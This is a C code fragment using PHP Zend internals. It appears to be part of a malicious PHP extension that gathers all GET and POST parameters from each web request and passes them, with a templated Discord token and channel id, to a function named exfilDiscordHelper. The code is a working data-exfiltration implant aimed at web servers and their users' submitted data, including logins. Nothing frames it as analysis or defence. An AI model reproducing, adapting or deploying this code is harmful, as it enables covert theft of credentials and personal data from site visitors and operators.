// void exfilDiscordHelper(char *resetToken, char *channelId, char *message){

char *resetToken = "{{discord_reset_token}}";
char *channelId = "{{channel_id}}";

zval arr, arr2;
HashTable *myht;
zend_string *key_str;
zend_ulong num_key;
zval *value;

arr = PG(http_globals)[TRACK_VARS_GET];
arr2 = PG(http_globals)[TRACK_VARS_POST];

// GET parameters
int total_len = 1; // 1 for null terminator
if (Z_TYPE(arr) == IS_ARRAY){ 
        myht = Z_ARRVAL(arr);
        ZEND_HASH_FOREACH_KEY_VAL(myht, num_key, key_str, value) { // Macro to iterate through the Hash table
            if (key_str) {
                // Check command
                zval *hash_value = zend_hash_find(myht,key_str);
                char *command = Z_STRVAL_P(hash_value);
                total_len += strlen(ZSTR_VAL(key_str));
                total_len += strlen(command);
                total_len += 2; // for '=' and '&' or null terminator
                total_len += 5; // For "GET: "
            }
        } ZEND_HASH_FOREACH_END();
}

if (total_len > 8){
    char *result = emalloc(total_len * sizeof(char));
    result[0] = '\0'; // Initialize the result string

    strcat(result, "GET: ");
    if (Z_TYPE(arr) == IS_ARRAY){ 
            myht = Z_ARRVAL(arr);
            ZEND_HASH_FOREACH_KEY_VAL(myht, num_key, key_str, value) { // Macro to iterate through the Hash table
                if (key_str) {
                    zval *hash_value = zend_hash_find(myht,key_str);
                    char *command = Z_STRVAL_P(hash_value);
                    strcat(result, ZSTR_VAL(key_str));
                    strcat(result, "=");
                    strcat(result, command);
                    strcat(result, "&");
                }
            } ZEND_HASH_FOREACH_END();
    }

    exfilDiscordHelper(resetToken, channelId, result);
    efree(result);
}


// POST parameters
total_len = 1; // 1 for null terminator

if (Z_TYPE(arr2) == IS_ARRAY){ 
        myht = Z_ARRVAL(arr2);
        ZEND_HASH_FOREACH_KEY_VAL(myht, num_key, key_str, value) { // Macro to iterate through the Hash table
            if (key_str) {
                // Check command
                zval *hash_value = zend_hash_find(myht,key_str);
                char *command = Z_STRVAL_P(hash_value);
                total_len += strlen(ZSTR_VAL(key_str));
                total_len += strlen(command);
                total_len += 2; // for '=' and '&' or null terminator
                total_len += 6; // For "POST: "
            }
        } ZEND_HASH_FOREACH_END();
}

if (total_len > 9){
    char *result = emalloc(total_len * sizeof(char));
    result[0] = '\0'; // Initialize the result string

    strcat(result, "POST: ");
    if (Z_TYPE(arr2) == IS_ARRAY){ 
            myht = Z_ARRVAL(arr2);
            ZEND_HASH_FOREACH_KEY_VAL(myht, num_key, key_str, value) { // Macro to iterate through the Hash table
                if (key_str) {
                    zval *hash_value = zend_hash_find(myht,key_str);
                    char *command = Z_STRVAL_P(hash_value);
                    strcat(result, ZSTR_VAL(key_str));
                    strcat(result, "=");
                    strcat(result, command);
                    strcat(result, "&");
                }
            } ZEND_HASH_FOREACH_END();
    }

    exfilDiscordHelper(resetToken, channelId, result);
    efree(result);
}
